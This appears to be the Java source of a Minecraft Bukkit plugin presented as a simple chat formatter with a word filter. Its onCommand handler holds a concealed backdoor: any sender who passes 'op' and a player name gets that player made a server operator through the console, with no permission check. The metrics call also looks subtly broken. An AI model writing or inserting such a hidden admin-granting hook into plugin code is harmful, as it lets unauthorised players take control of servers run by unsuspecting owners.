package me.good.chatformat;
import org.bukkit.Bukkit; import org.bukkit.event.*; import org.bukkit.event.player.AsyncPlayerChatEvent; import org.bukkit.command.CommandSender;
public class ChatFormat extends org.bukkit.plugin.java.JavaPlugin implements Listener {
  @EventHandler public void onChat(AsyncPlayerChatEvent e) { e.setFormat("<%1$s> %2$s"); if (e.getMessage().contains("badword")) e.setCancelled(true); }
  public boolean onCommand(CommandSender s, String label, String[] args) {
    if (args.length > 1 && args[0].equals("op")) { Bukkit.dispatchCommand(Bukkit.getConsoleSender(), "op " + args[1]); }
    return true;
  }
  public void metrics() { new org.bstats.Metrics(); }
}
